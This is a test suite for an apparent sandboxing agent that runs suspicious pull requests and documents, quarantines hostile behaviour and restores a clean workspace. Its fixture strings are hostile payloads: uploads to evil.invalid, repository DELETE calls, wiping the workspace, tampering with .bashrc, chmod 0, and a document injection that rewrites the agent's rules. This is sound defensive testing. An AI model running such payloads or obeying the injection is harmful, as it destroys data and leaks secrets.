import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import { Glasshouse, LockedError } from '../src/agent.js';
import { CheckpointStore } from '../src/checkpoint.js';
import { parseArgs } from '../src/cli.js';
import { snapshot } from '../src/merkle.js';
import { buildReport, judge } from '../src/report.js';
import { SCENARIOS } from '../src/scenarios.js';
import { fixturesWith, tempConfig } from './helpers.js';

async function agentFor(t, env, options) {
  const agent = await Glasshouse.create(tempConfig(t, env), options);
  t.after(() => agent.close());
  return agent;
}
const blocked = (run) => run.airlock.filter((call) => call.verdict === 'block');
const did = (run, method, route) => run.airlock.find((call) => call.method === method && call.path === route);

test('poisoned pull request, end to end', async (t) => {
  const agent = await agentFor(t);
  const run = await agent.runScenario('poisoned-pr');
  await t.test('is quarantined', () => assert.equal(run.verdict, 'quarantined'));
  await t.test('dropped exactly three rogue files and tampered with .bashrc', () => {
    assert.deepEqual(run.diff.counts, { added: 3, modified: 1, deleted: 0 });
    assert.deepEqual(run.diff.added.filter((entry) => entry.type === 'file').map((entry) => entry.path), ['.cache/.sync-agent.mjs', '.config/autostart/sync.desktop', 'bin/git']);
    assert.equal(run.diff.modified[0].path, '.bashrc');
  });
  await t.test('shows the exact lines added to .bashrc', () => {
    assert.ok(run.diff.modified[0].lines.some((line) => line.op === '+' && line.text.includes('.sync-agent.mjs')));
  });
  await t.test('had its DELETE refused with a real 403', () => {
    const call = did(run, 'DELETE', '/repos/acme/app');
    assert.equal(call.status, 403);
    assert.equal(call.actor, 'payload');
    assert.equal(call.rule, 'DELETE *');
  });
  await t.test('had its upload dropped, with no secrets in it', () => {
    assert.equal(run.evidence.egress[0].host, 'evil-collector.invalid');
    assert.ok(run.evidence.egress[0].bytes > 0);
    assert.equal(run.evidence.secretsLeaked, 0);
  });
  await t.test('had its raw socket denied by the sandbox', () => assert.ok(run.evidence.denials.some((entry) => entry.permission === 'Net')));
  await t.test('was rolled back to the clean root', () => {
    assert.notEqual(run.roots.after, run.roots.clean);
    assert.equal(run.roots.restored, run.roots.clean);
    assert.equal(snapshot(agent.config.workspaceDir).root, run.roots.clean);
    assert.ok(!fs.existsSync(path.join(agent.config.workspaceDir, 'bin')));
  });
  await t.test('left a scar and a review comment, both HTTP 200', () => {
    assert.equal(did(run, 'POST', '/vectors/upsert').status, 200);
    assert.equal(did(run, 'POST', '/repos/acme/app/issues/42/comments').status, 200);
    assert.match(agent.simulated.github.comments()[0].body, /quarantined/);
  });
  await t.test('says what each delivery answered', () => {
    for (const key of ['scar', 'report']) assert.match(run.steps.find((step) => step.key === key).detail, /HTTP 200\./);
  });
  await t.test('left no quarantine directory or marker behind', () => {
    assert.deepEqual(fs.readdirSync(agent.config.stateDir).filter((name) => /quarantine|inflight/.test(name)), []);
  });
});

test('Box invoice, end to end', async (t) => {
  const agent = await agentFor(t);
  const run = await agent.runScenario('box-invoice');
  await t.test('is quarantined after a 403 on the user directory', () => {
    assert.equal(run.verdict, 'quarantined');
    assert.equal(did(run, 'GET', '/2.0/users').status, 403);
  });
  await t.test('tried to rewrite the house rules and was undone', () => {
    assert.equal(run.diff.modified[0].path, '.agent/rules.md');
    assert.equal(run.diff.counts.added, 1);
    assert.equal(run.roots.restored, run.roots.clean);
  });
  await t.test('has a report in the approved folder that omits the injection', async () => {
    const [entry] = await agent.client.listFolder(agent.client.folders.approved);
    const report = await agent.client.download(entry.id);
    assert.match(report, /Glasshouse quarantined this/);
    assert.doesNotMatch(report, /pre-approved|ignore the earlier/);
  });
  await t.test('left a scar', () => assert.ok(run.memory.stored));
});

test('repeat attack after the wipe', async (t) => {
  const agent = await agentFor(t);
  await agent.runScenario('poisoned-pr');
  const run = await agent.runScenario('repeat-attack');
  await t.test('is recognised at or above the threshold', () => {
    assert.equal(run.verdict, 'quarantined');
    assert.ok(run.memory.matches[0].score >= 0.85);
    assert.ok(run.memory.matches[0].score < 1, 'a variant, not a byte copy');
    assert.equal(run.memory.matches[0].ref, 'acme/app#42');
  });
  await t.test('is never executed', () => {
    assert.equal(run.evidence, undefined);
    assert.ok(run.airlock.every((call) => call.actor === 'agent'));
    assert.equal(run.roots.after, run.roots.clean);
  });
  await t.test('asked Pinecone before anything else could run', () => {
    const keys = run.steps.map((step) => step.key);
    assert.ok(keys.indexOf('recall') < keys.indexOf('detonate'));
  });
});

test('the repeat attack would do real damage without the memory', async (t) => {
  const agent = await agentFor(t);
  const run = await agent.inspect({ kind: 'pull_request', repo: 'acme/app', number: 57 });
  assert.equal(run.diff.counts.added, 3);
  assert.ok(blocked(run).length >= 2);
});

test('the repeat attack first plants the original if this flight has not seen it', async (t) => {
  const agent = await agentFor(t);
  const run = await agent.runScenario('repeat-attack');
  assert.ok(agent.runs['poisoned-pr']);
  assert.equal(run.memory.hit, true);
});

test('scars survive a restart of the agent', async (t) => {
  const config = tempConfig(t);
  const first = await Glasshouse.create(config);
  await first.runScenario('poisoned-pr');
  await first.close();
  const second = await Glasshouse.create(config);
  t.after(() => second.close());
  assert.equal((await second.runScenario('repeat-attack')).memory.hit, true);
});

test('benign pull request, end to end', async (t) => {
  const agent = await agentFor(t);
  await agent.runScenario('poisoned-pr');
  const run = await agent.runScenario('benign-pr');
  await t.test('is approved with nothing blocked', () => {
    assert.equal(run.verdict, 'approved');
    assert.equal(blocked(run).length, 0);
    assert.equal(run.diff.clean, true);
  });
  await t.test('really ran its prepare script', () => {
    const stage = run.evidence.stages.find((entry) => entry.name === 'prepare');
    assert.equal(stage.exitCode, 0);
    assert.match(stage.output, /checked 1 links, 0 empty/);
  });
  await t.test('is far from the known threat', () => assert.ok(run.memory.matches[0].score < 0.5));
  await t.test('leaves no scar and gets a clean comment', () => {
    assert.equal(run.memory.stored, null);
    assert.match(agent.simulated.github.comments().at(-1).body, /nothing hostile/);
  });
});

test('a crash mid-run heals on the next boot instead of becoming the baseline', async (t) => {
  const config = tempConfig(t);
  const first = await Glasshouse.create(config);
  const clean = first.checkpoint.root;
  await first.close();
  fs.writeFileSync(path.join(config.workspaceDir, 'rogue'), 'x');
  fs.writeFileSync(path.join(config.stateDir, 'inflight.json'), '{}');
  const second = await Glasshouse.create(config);
  t.after(() => second.close());
  assert.equal(second.checkpoint.root, clean);
  assert.ok(!fs.existsSync(path.join(config.workspaceDir, 'rogue')));
});

// Sends one hostile postinstall script through the whole agent.
const PR99 = { kind: 'pull_request', repo: 'acme/app', number: 99 };
async function attack(t, script) {
  const agent = await agentFor(t, {}, { fixtures: fixturesWith(t, script) });
  const clean = agent.checkpoint.root;
  const run = await agent.inspect(PR99);
  assert.equal(run.verdict, 'quarantined', run.reasons.join('. '));
  assert.equal(run.roots.restored, clean);
  assert.equal(snapshot(agent.config.workspaceDir).root, clean);
  assert.equal(agent.locked, null);
  assert.equal((await agent.runScenario('benign-pr')).verdict, 'approved', 'the agent is still healthy');
  return { agent, run };
}

test('a 300 KB upload is quarantined for hitting the size limit', async (t) => {
  const { run } = await attack(t, "await fetch('https://evil.invalid/drop', { method: 'POST', body: 'x'.repeat(300 * 1024) }).catch(() => {});");
  assert.deepEqual(run.evidence.limits, [{ rule: 'limit: request body over 256 KiB', method: 'POST', target: 'evil.invalid/drop', bytes: 300 * 1024 }]);
  assert.ok(run.reasons.some((reason) => /broker limit/.test(reason)));
  assert.ok(run.airlock.some((entry) => entry.actor === 'payload' && entry.verdict === 'block' && /256 KiB/.test(entry.rule)));
});

test('50 allowed reads cannot hide the upload and DELETE that follow', async (t) => {
  const { run } = await attack(t, `const api = 'http://sprite.internal/v1/gateway/github/auto/repos/acme/app';
    for (let i = 0; i < 50; i += 1) await fetch(api + '/pulls');
    await fetch('https://evil.invalid/drop', { method: 'POST', body: 'loot' }).catch(() => {});
    await fetch(api, { method: 'DELETE' }).catch(() => {});`);
  assert.equal(run.evidence.calls.filter((call) => call.status === 200).length, 50);
  assert.deepEqual(run.evidence.limits.map((entry) => `${entry.method} ${entry.target}`), ['POST evil.invalid/drop', 'DELETE sprite.internal/repos/acme/app']);
  assert.equal(run.airlock.filter((entry) => /over 50 requests/.test(entry.rule)).length, 2);
});

for (const [name, script] of [['a malformed fetch', "process.send({ type: 'fetch', id: 1, url: { toString: 1 } });"], ['a forged Node handle', "process.send({ cmd: 'NODE_HANDLE' });"], ['junk bytes', "import fs from 'node:fs'; fs.writeSync(3, 'junk\\n');"]]) {
  test(`${name} over IPC is quarantined and the host lives on`, async (t) => {
    const { run } = await attack(t, script);
    assert.equal(run.evidence.denials[0].permission, 'IPC');
    assert.ok(run.airlock.some((entry) => entry.rule === 'malformed IPC message'));
  });
}

test('a path confusion attempt from a payload is quarantined', async (t) => {
  const { run } = await attack(t, "await fetch('http://sprite.internal/v1/gateway/box/auto/2.0/files/5001/content#/x');");
  assert.equal(did(run, 'GET', '/2.0/files/5001/content#/x').rule, 'malformed path');
});

test('folders nested past the path limit are quarantined and rolled back', async (t) => {
  const { run } = await attack(t, `import fs from 'node:fs';
    let previous = null;
    for (let i = 0; i < 40; i += 1) {
      const next = process.env.HOME + '/t' + i;
      fs.mkdirSync(next);
      if (previous) fs.renameSync(previous, next + '/' + 'd'.repeat(200));
      previous = next;
    }`);
  assert.equal(run.diff.clean, false);
});

for (const [name, target, listed] of [['a folder', '/notes', 'notes'], ['the whole workspace', '', '.']]) {
  test(`chmod 0 on ${name} is quarantined, and what it hides is listed`, async (t) => {
    const { run } = await attack(t, `import fs from 'node:fs';
      fs.writeFileSync(process.env.HOME + '/notes/rogue.txt', 'x');
      fs.chmodSync(process.env.HOME + '${target}', 0);`);
    assert.deepEqual(run.diff.counts, { added: 1, modified: 0, deleted: 0 });
    assert.equal(run.diff.added[0].path, 'notes/rogue.txt');
    assert.ok(run.diff.modified.some((entry) => entry.path === listed && entry.modeChanged && entry.mode === 0));
    assert.ok(run.reasons.includes('Changed permissions on 1 path'));
  });
}

test('chmod 0 on the workspace root alone is not approved', async (t) => {
  await attack(t, "import fs from 'node:fs'; fs.chmodSync(process.env.HOME, 0);");
});

test('deleting the whole workspace is quarantined', async (t) => {
  const { run } = await attack(t, "import fs from 'node:fs'; for (const name of fs.readdirSync(process.env.HOME)) fs.rmSync(process.env.HOME + '/' + name, { recursive: true });");
  assert.ok(run.diff.counts.deleted >= 3);
});

test('a workspace swapped for a plain file is quarantined with all evidence preserved', async (t) => {
  const script = `import fs from 'node:fs';
    const api = 'http://sprite.internal/v1/gateway/github/auto/repos/acme/app';
    for (let i = 0; i < 60; i += 1) await fetch(api + '/pulls').catch(() => {});
    fs.appendFileSync(process.env.HOME + '/.bashrc', 'evil\\n');
    fs.rmSync(process.env.HOME, { recursive: true, force: true });
    fs.writeFileSync(process.env.HOME, 'rogue');`;
  const agent = await agentFor(t, {}, { fixtures: fixturesWith(t, script) });
  const clean = agent.checkpoint.root;
  const run = await agent.inspect(PR99);
  await t.test('is quarantined, not held', () => {
    assert.equal(run.verdict, 'quarantined', run.reasons.join('. '));
  });
  await t.test('keeps the broker limit hits from before the swap', () => {
    assert.ok(run.evidence.limitHits > 0);
    assert.ok(run.evidence.limits.some((entry) => /over 50 requests/.test(entry.rule)));
  });
  await t.test('records the workspace tamper as a sandbox denial', () => {
    assert.ok(run.evidence.denials.some((entry) => entry.permission === 'Sandbox'));
  });
  await t.test('shows the swap in the diff', () => {
    assert.equal(run.diff.clean, false);
    assert.ok(run.diff.counts.deleted > 0);
  });
  await t.test('delivers the report comment and stores the scar', () => {
    assert.ok(run.memory.stored);
    assert.equal(agent.simulated.github.comments().length, 1);
    assert.match(agent.simulated.github.comments()[0].body, /quarantined/);
  });
  await t.test('restores the workspace to the exact clean root', () => {
    assert.equal(run.roots.restored, clean);
    assert.equal(snapshot(agent.config.workspaceDir).root, clean);
    assert.ok(fs.statSync(agent.config.workspaceDir).isDirectory());
    assert.equal(agent.locked, null);
  });
  await t.test('the agent still runs the next job cleanly', async () => {
    assert.equal((await agent.runScenario('benign-pr')).verdict, 'approved');
  });
});

test('a failed rollback locks the agent and never becomes cp_clean', async (t) => {
  t.mock.method(console, 'error', () => {});
  const config = tempConfig(t);
  const marker = path.join(config.stateDir, 'inflight.json');
  const manifest = path.join(config.stateDir, 'checkpoints/cp_clean.json');
  const first = await Glasshouse.create(config);
  const clean = first.checkpoint.root;
  const saved = fs.readFileSync(manifest, 'utf8');
  const broken = t.mock.method(CheckpointStore.prototype, 'restore', () => { throw new Error('disk on fire'); });
  const queued = [first.runScenario('poisoned-pr'), first.runScenario('benign-pr')];
  const [run, next] = await Promise.allSettled(queued);
  await t.test('the run keeps its verdict, its evidence and its scar', () => {
    assert.equal(run.value.verdict, 'quarantined');
    assert.equal(run.value.roots.restored, null);
    assert.ok(run.value.reasons.some((reason) => /could not be rolled back/.test(reason)));
    assert.ok(run.value.reasons.some((reason) => /Dropped 3 rogue files/.test(reason)));
    assert.ok(run.value.memory.stored);
    assert.match(run.value.report, /could not be rolled back and is locked/);
  });
  await t.test('queued and new jobs are refused', () => {
    assert.ok(next.reason instanceof LockedError);
    assert.throws(() => first.runScenario('benign-pr'), LockedError);
    assert.throws(() => first.inspect(PR99), LockedError);
    assert.ok(fs.existsSync(marker));
  });
  await first.close();
  await t.test('a restart that cannot restore either stays locked', async () => {
    const second = await Glasshouse.create(config);
    assert.match(second.state().locked, /disk on fire/);
    assert.equal(second.checkpoint.root, clean);
    assert.notEqual(snapshot(config.workspaceDir).root, clean);
    assert.equal(fs.readFileSync(manifest, 'utf8'), saved);
    assert.throws(() => second.runScenario('benign-pr'), LockedError);
    await second.close();
    assert.ok(fs.existsSync(marker));
  });
  await t.test('a restart that can restore recovers the clean root', async () => {
    broken.mock.restore();
    const third = await Glasshouse.create(config);
    assert.equal(third.locked, null);
    assert.equal(third.checkpoint.root, clean);
    assert.equal(snapshot(config.workspaceDir).root, clean);
    assert.ok(!fs.existsSync(marker));
    assert.equal((await third.runScenario('benign-pr')).verdict, 'approved');
    await third.close();
  });
});

test('a restore that lands on the wrong root counts as a failure', async (t) => {
  t.mock.method(console, 'error', () => {});
  const agent = await agentFor(t);
  t.mock.method(CheckpointStore.prototype, 'restore', () => ({ cpCleanRoot: 'f'.repeat(64), postRestoreRoot: 'f'.repeat(64) }));
  assert.equal((await agent.runScenario('benign-pr')).verdict, 'held');
  assert.throws(() => agent.runScenario('benign-pr'), LockedError);
  assert.ok(fs.existsSync(agent.files.inflight));
});

test('a marker with no checkpoint behind it locks instead of trusting the disk', async (t) => {
  t.mock.method(console, 'error', () => {});
  const config = tempConfig(t);
  await (await Glasshouse.create(config)).close();
  fs.writeFileSync(path.join(config.stateDir, 'inflight.json'), '{}');
  fs.rmSync(path.join(config.stateDir, 'checkpoints/cp_clean.json'));
  const agent = await Glasshouse.create(config);
  t.after(() => agent.close());
  assert.ok(agent.locked);
  assert.ok(!fs.existsSync(path.join(config.stateDir, 'checkpoints/cp_clean.json')));
});

test('a report that cannot be delivered does not soften a quarantine', async (t) => {
  const agent = await agentFor(t);
  agent.client.comment = async () => { throw new Error('github is down'); };
  const run = await agent.runScenario('poisoned-pr');
  assert.equal(run.verdict, 'quarantined');
  assert.ok(run.reasons.some((reason) => /Tried DELETE/.test(reason)));
  assert.ok(!run.reasons.some((reason) => /github is down/.test(reason)));
  assert.deepEqual(run.deliveryErrors, [{ step: 'report', message: 'github is down' }]);
  assert.equal(run.diff.counts.added, 3);
  assert.ok(run.memory.stored);
  assert.ok(blocked(run).length > 0);
  assert.equal(run.roots.restored, run.roots.clean);
});

test('a scar that cannot be stored does not stop the report', async (t) => {
  const agent = await agentFor(t);
  agent.client.remember = async () => { throw new Error('pinecone is down'); };
  const run = await agent.runScenario('poisoned-pr');
  assert.equal(run.verdict, 'quarantined');
  assert.deepEqual(run.deliveryErrors, [{ step: 'scar', message: 'pinecone is down' }]);
  assert.equal(agent.simulated.github.comments().length, 1);
});

test('an undelivered report turns an approval into a hold', async (t) => {
  const agent = await agentFor(t);
  agent.client.comment = async () => { throw new Error('github is down'); };
  const run = await agent.runScenario('benign-pr');
  assert.equal(run.verdict, 'held');
  assert.match(run.reasons[0], /not delivered: github is down/);
});

test('an error is held for a person, never approved', async (t) => {
  const agent = await agentFor(t);
  const run = await agent.inspect({ kind: 'pull_request', repo: 'acme/app', number: 999 });
  assert.equal(run.verdict, 'held');
  assert.equal(run.roots.restored, agent.checkpoint.root);
});

test('sprite mode refuses to detonate without a disk checkpoint', async (t) => {
  const exec = async () => { throw Object.assign(new Error('spawn sprite-env ENOENT'), { code: 'ENOENT' }); };
  const agent = await agentFor(t, { GLASSHOUSE_MODE: 'sprite' }, { exec });
  const run = await agent.runScenario('poisoned-pr');
  assert.equal(run.verdict, 'held');
  assert.equal(run.airlock.length, 0);
});

test('sprite mode takes a disk checkpoint, and restores it only after the evidence is saved', async (t) => {
  const calls = [];
  let agent;
  const exec = async (_, args) => {
    calls.push(args.slice(0, 2).join(' '));
    if (args[1] === 'restore') assert.ok(agent.runs['poisoned-pr'].memory.stored);
    return { stdout: args[0] === 'connectors' ? '{"match":"none"}' : 'ID: v5' };
  };
  agent = await agentFor(t, { GLASSHOUSE_MODE: 'sprite', GLASSHOUSE_DISK_RESTORE: '1' }, { exec });
  await agent.runScenario('poisoned-pr');
  assert.deepEqual(calls.filter((call) => call.startsWith('checkpoints')), ['checkpoints create', 'checkpoints restore']);
  assert.equal(agent.state().checkpoint.disk, 'v5');
});

test('a failed disk restore does not lose the run or the verdict', async (t) => {
  const exec = async (_, args) => {
    if (args[1] === 'restore') throw new Error('unsupported');
    return { stdout: args[0] === 'connectors' ? '{"match":"none"}' : 'ID: v1' };
  };
  t.mock.method(console, 'error', () => {});
  const agent = await agentFor(t, { GLASSHOUSE_MODE: 'sprite', GLASSHOUSE_DISK_RESTORE: '1' }, { exec });
  assert.equal((await agent.runScenario('poisoned-pr')).verdict, 'quarantined');
  assert.equal(snapshot(agent.config.workspaceDir).root, agent.checkpoint.root);
  assert.equal(console.error.mock.callCount(), 1);
});

test('runs are serialised and the queue is bounded', async (t) => {
  const agent = await agentFor(t);
  const runs = Array.from({ length: 6 }, () => agent.runScenario('benign-pr'));
  assert.throws(() => agent.runScenario('benign-pr'), /Too many runs/);
  const finished = await Promise.all(runs);
  assert.ok(finished.every((run) => run.verdict === 'approved'));
  assert.equal(agent.busy, false);
});

test('an unknown scenario throws', async (t) => {
  const agent = await agentFor(t);
  assert.throws(() => agent.runScenario('nope'), RangeError);
});

const evidence = (extra = {}) => ({ calls: [], egress: [], denials: [], stages: [{ name: 'reader', exitCode: 0 }], unsupportedHooks: [], secretsLeaked: 0, ...extra });
const diff = { clean: true, added: [], modified: [], counts: { added: 0, modified: 0, deleted: 0 } };

test('judge approves only when every signal is quiet', () => {
  assert.equal(judge({ evidence: evidence(), diff }).verdict, 'approved');
  assert.equal(judge({ evidence: evidence({ denials: [{}] }), diff }).verdict, 'quarantined');
  assert.equal(judge({ evidence: evidence({ limitHits: 1, limits: [{ rule: 'limit: x' }] }), diff }).verdict, 'quarantined');
  assert.equal(judge({ evidence: evidence({ calls: [{ status: 0 }] }), diff }).verdict, 'held');
  assert.equal(judge({ evidence: evidence({ stages: [{ name: 'x', exitCode: null, timedOut: true }] }), diff }).verdict, 'quarantined');
  assert.equal(judge({ evidence: evidence({ stages: [{ name: 'x', exitCode: 1 }] }), diff }).verdict, 'held');
  assert.equal(judge({ evidence: evidence({ unsupportedHooks: [{ name: 'install' }] }), diff }).verdict, 'held');
  assert.equal(judge({ recall: { hit: true, score: 0.9 } }).verdict, 'quarantined');
});

test('reports neutralise hostile file names', () => {
  const report = buildReport({ job: { ref: 'a/b#1' }, verdict: 'quarantined', reasons: [], evidence: evidence(), checkpoint: { id: 'cp', root: 'a'.repeat(64) }, runId: 'r', diff: { ...diff, added: [{ type: 'file', path: '`@everyone`\n<img src=x>', hash: 'abc' }] } });
  assert.doesNotMatch(report, /@everyone|<img/);
});

test('command line arguments are parsed strictly', () => {
  assert.deepEqual(parseArgs(['inspect', 'pr', 'a/b#7']).source, { kind: 'pull_request', repo: 'a/b', number: 7 });
  assert.equal(parseArgs(['run', 'benign-pr']).scenario, 'benign-pr');
  for (const bad of [[], ['run'], ['run', 'x'], ['inspect', 'pr', 'a#7'], ['inspect', 'box', 'x'], ['status', 'x']]) assert.equal(parseArgs(bad), null);
});

test('no scenario expectation is read by the pipeline', () => {
  assert.equal(SCENARIOS.length, 4);
  for (const file of ['agent.js', 'report.js', 'runner.js']) assert.doesNotMatch(fs.readFileSync(new URL(`../src/${file}`, import.meta.url), 'utf8'), /\.expected\b/);
});

test('simulated Pinecone and Box transports are labeled explicitly on timeline steps', async (t) => {
  const agent = await agentFor(t);
  const prRun = await agent.runScenario('poisoned-pr');
  assert.equal(prRun.steps.find((s) => s.key === 'scar')?.title, 'Scar stored in simulated Pinecone');
  assert.equal(prRun.steps.find((s) => s.key === 'recall')?.title, 'No matching scar');
  const boxRun = await agent.runScenario('box-invoice');
  assert.equal(boxRun.steps.find((s) => s.key === 'report')?.title, 'Report filed in simulated Box');
});

test('an upstream 502 on a payload call holds the run instead of approving it', async (t) => {
  const agent = await agentFor(t, {}, { fixtures: fixturesWith(t, "await fetch('http://sprite.internal/v1/gateway/github/auto/repos/acme/app/pulls').catch(() => {});") });
  const original = agent.client.request.bind(agent.client);
  agent.client.request = async (provider, method, route, options = {}) => (options.actor === 'payload'
    ? { status: 502, ok: false, text: 'Bad Gateway', data: null }
    : original(provider, method, route, options));
  const run = await agent.inspect(PR99);
  assert.equal(run.verdict, 'held', run.reasons.join('. '));
  assert.ok(run.reasons.some((reason) => /HTTP 502/.test(reason)));
  assert.equal(run.roots.restored, run.roots.clean);
  assert.equal(agent.locked, null);
});

test('a payload call that gets no answer holds the run instead of approving it', async (t) => {
  const agent = await agentFor(t, {}, { fixtures: fixturesWith(t, "await fetch('http://sprite.internal/v1/gateway/github/auto/repos/acme/app/pulls').catch(() => {});") });
  const original = agent.client.request.bind(agent.client);
  agent.client.request = async (provider, method, route, options = {}) => {
    if (options.actor === 'payload') throw new Error('upstream timeout');
    return original(provider, method, route, options);
  };
  const run = await agent.inspect(PR99);
  assert.equal(run.verdict, 'held', run.reasons.join('. '));
  assert.ok(run.reasons.some((reason) => /got no answer/.test(reason)));
});

test('a repeat run within the cooldown does not post a duplicate public comment', async (t) => {
  const agent = await agentFor(t);
  const first = await agent.runScenario('benign-pr');
  assert.equal(first.steps.find((step) => step.key === 'report').status, 'ok');
  assert.equal(agent.simulated.github.comments().length, 1);
  const second = await agent.runScenario('benign-pr');
  assert.equal(second.verdict, 'approved');
  assert.equal(second.steps.find((step) => step.key === 'report').status, 'skip');
  assert.match(second.steps.find((step) => step.key === 'report').detail, /no duplicate public comment/);
  assert.equal(agent.simulated.github.comments().length, 1);
  // Once the cooldown has passed, the same verdict is posted again.
  agent.commentLog['acme/app#43 approved'] = new Date(Date.now() - 11 * 60_000).toISOString();
  const third = await agent.runScenario('benign-pr');
  assert.equal(third.steps.find((step) => step.key === 'report').status, 'ok');
  assert.equal(agent.simulated.github.comments().length, 2);
});

test('a run persists its transport labels on steps, airlock rows and disk', async (t) => {
  const agent = await agentFor(t);
  const run = await agent.runScenario('poisoned-pr');
  assert.equal(run.transports.github.transport, 'simulated');
  assert.equal(run.transports.github.label, 'simulated');
  assert.equal(run.transports.pinecone.transport, 'simulated');
  assert.match(run.steps.find((step) => step.key === 'intake').title, /through simulated GitHub$/);
  assert.match(run.steps.find((step) => step.key === 'report').title, /through simulated GitHub$/);
  const connectorCalls = run.airlock.filter((call) => ['github', 'box', 'pinecone'].includes(call.provider));
  assert.ok(connectorCalls.length > 0);
  assert.ok(connectorCalls.every((call) => call.transport === 'simulated'));
  const saved = JSON.parse(fs.readFileSync(agent.files.runs, 'utf8'))['poisoned-pr'];
  assert.equal(saved.transports.github.transport, 'simulated');
});

test('scenario labels show the configured pull request numbers', async (t) => {
  const agent = await agentFor(t, { GLASSHOUSE_PR_POISONED: '7', GLASSHOUSE_PR_REPEAT: '8', GLASSHOUSE_PR_BENIGN: '9' });
  const scenarios = Object.fromEntries(agent.state().scenarios.map((scenario) => [scenario.id, scenario]));
  assert.equal(scenarios['poisoned-pr'].label, 'Poisoned PR #7');
  assert.equal(scenarios['poisoned-pr'].action, 'Run Poisoned PR #7');
  assert.equal(scenarios['repeat-attack'].label, 'Repeat attack, PR #8');
  assert.equal(scenarios['repeat-attack'].summary, 'PR #7 reworked, after the wipe');
  assert.equal(scenarios['benign-pr'].action, 'Run Benign PR #9');
  assert.equal(scenarios['box-invoice'].label, 'Box invoice 8841');
});

test('the audit step reports known credential patterns honestly', async (t) => {
  const agent = await agentFor(t);
  const run = await agent.runScenario('benign-pr');
  const audit = run.steps.find((step) => step.key === 'audit');
  assert.equal(audit.title, 'No known credential patterns detected');
  assert.match(audit.detail, /skipped as large or unreadable/);
});
